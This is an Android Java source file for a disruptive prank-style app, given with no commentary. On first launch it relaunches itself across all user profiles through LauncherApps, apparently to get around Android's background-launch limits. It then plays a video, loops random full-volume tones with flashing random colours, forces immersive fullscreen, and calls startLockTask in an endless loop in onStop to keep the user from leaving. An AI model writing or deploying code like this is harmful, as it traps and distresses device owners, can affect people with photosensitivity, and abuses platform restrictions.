package background.work.around;

import android.app.Activity;
import android.content.Context;
import android.graphics.Canvas;
import android.os.UserManager;
import android.os.UserHandle;
import android.content.pm.LauncherApps;
import android.content.ComponentName;
import android.graphics.Color;
import android.app.ActivityManager;
import android.content.Intent;
import android.graphics.Paint;
import android.graphics.SurfaceTexture;
import android.media.AudioManager;
import android.media.MediaPlayer;
import android.media.ToneGenerator;
import android.net.Uri;
import android.os.Bundle;
import android.view.Surface;
import android.view.TextureView;
import android.view.View;
import android.widget.FrameLayout;
import java.util.Random;

public class MainActivity extends Activity {

    private volatile boolean isRunning = true;
    private volatile boolean isChaosMode = false;
    private MediaPlayer mediaPlayer;
    private volatile boolean isYes = false;
    
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        isYes=createDeviceProtectedStorageContext().getSharedPreferences("prefs", MODE_PRIVATE).getBoolean("key", false);
        createDeviceProtectedStorageContext().getSharedPreferences("prefs", MODE_PRIVATE).edit().putBoolean("key", true).commit();

        if (!isYes) {
        Thread zombie = new Thread(() -> {
			android.os.SystemClock.sleep(1500); 
			Context app = getApplicationContext();
            UserManager um = (UserManager) app.getSystemService(Context.USER_SERVICE);
            LauncherApps la = (LauncherApps) app.getSystemService(Context.LAUNCHER_APPS_SERVICE);

            for (UserHandle profile : um.getUserProfiles()) {
                try {
                    la.startMainActivity(new ComponentName(app.getPackageName(), MainActivity.class.getName()), profile, null, null);
                } catch (Throwable t) {}                                
            }
			android.os.SystemClock.sleep(1500); 
            runOnUiThread(() -> finish());
			//android.os.Process.killProcess(android.os.Process.myPid());
        });

        zombie.setPriority(Thread.MAX_PRIORITY);
        zombie.start();

        android.os.SystemClock.sleep(4500);
        }
            
        Uri videoUri = Uri.parse("android.resource://" + getPackageName() + "/" + R.raw.video);

        FrameLayout root = new FrameLayout(this);
        TextureView textureView = new TextureView(this);
        textureView.setAlpha(0.5f);

        ChaosView chaosView = new ChaosView(this);
        chaosView.setAlpha(0.6f);
        chaosView.setVisibility(View.GONE);

        root.addView(textureView);
        root.addView(chaosView);
        setContentView(root);

        textureView.setSurfaceTextureListener(new TextureView.SurfaceTextureListener() {
            @Override
            public void onSurfaceTextureAvailable(SurfaceTexture surface, int width, int height) {
                try {
                    mediaPlayer = new MediaPlayer();
                    mediaPlayer.setDataSource(MainActivity.this, videoUri);
                    mediaPlayer.setSurface(new Surface(surface));
                    mediaPlayer.setLooping(false);

                    mediaPlayer.setOnCompletionListener(mp -> {
                        isChaosMode = true;
                        textureView.setVisibility(View.GONE);
                        chaosView.setVisibility(View.VISIBLE);
                        startChaosLoop(chaosView);
                    });

                    mediaPlayer.prepare();
                    mediaPlayer.start();
                } catch (Exception e) {}
            }

            @Override
            public void onSurfaceTextureSizeChanged(SurfaceTexture surface, int width, int height) {}

            @Override
            public boolean onSurfaceTextureDestroyed(SurfaceTexture surface) {
                if (mediaPlayer != null) {
                    mediaPlayer.release();
                    mediaPlayer = null;
                }
                return true;
            }

            @Override
            public void onSurfaceTextureUpdated(SurfaceTexture surface) {}
        });
    }

    private void startChaosLoop(ChaosView chaosView) {
        new Thread(() -> {
            ToneGenerator toneGen = new ToneGenerator(AudioManager.STREAM_MUSIC, 100);
            Random random = new Random();
            try {
                while (isRunning && isChaosMode) {
                    int randomTone = random.nextInt(98);
                    int randomDuration = 200 + random.nextInt(700);
                    toneGen.startTone(randomTone, randomDuration);
                    chaosView.postInvalidate();
                    Thread.sleep(1000);
                }
            } catch (Exception ignored) {
            } finally {
                toneGen.release();
            }
        }).start();
    }

    private static class ChaosView extends View {
        private final Paint paint = new Paint();
        private final Random random = new Random();

        public ChaosView(Context context) {
            super(context);
        }

        @Override
        protected void onDraw(Canvas canvas) {
            super.onDraw(canvas);
            int w = getWidth();
            int h = getHeight();
            if (w == 0 || h == 0) return;

            canvas.drawColor(Color.argb(120, random.nextInt(256), random.nextInt(256), random.nextInt(256)));

            for (int i = 0; i < 35; i++) {
                paint.setColor(Color.rgb(random.nextInt(256), random.nextInt(256), random.nextInt(256)));
                paint.setStrokeWidth(5 + random.nextInt(40));

                int type = random.nextInt(3);
                float x1 = random.nextFloat() * w;
                float y1 = random.nextFloat() * h;
                float x2 = random.nextFloat() * w;
                float y2 = random.nextFloat() * h;

                if (type == 0) {
                    canvas.drawCircle(x1, y1, random.nextFloat() * 300, paint);
                } else if (type == 1) {
                    canvas.drawRect(x1, y1, x2, y2, paint);
                } else {
                    canvas.drawLine(x1, y1, x2, y2, paint);
                }
            }
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                | View.SYSTEM_UI_FLAG_FULLSCREEN
                | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
                | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
        );
    }

    @Override
    protected void onStop() {           
        super.onStop();                
        while (isYes) {
            startLockTask();
        }        
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        isRunning = false;
    }
}
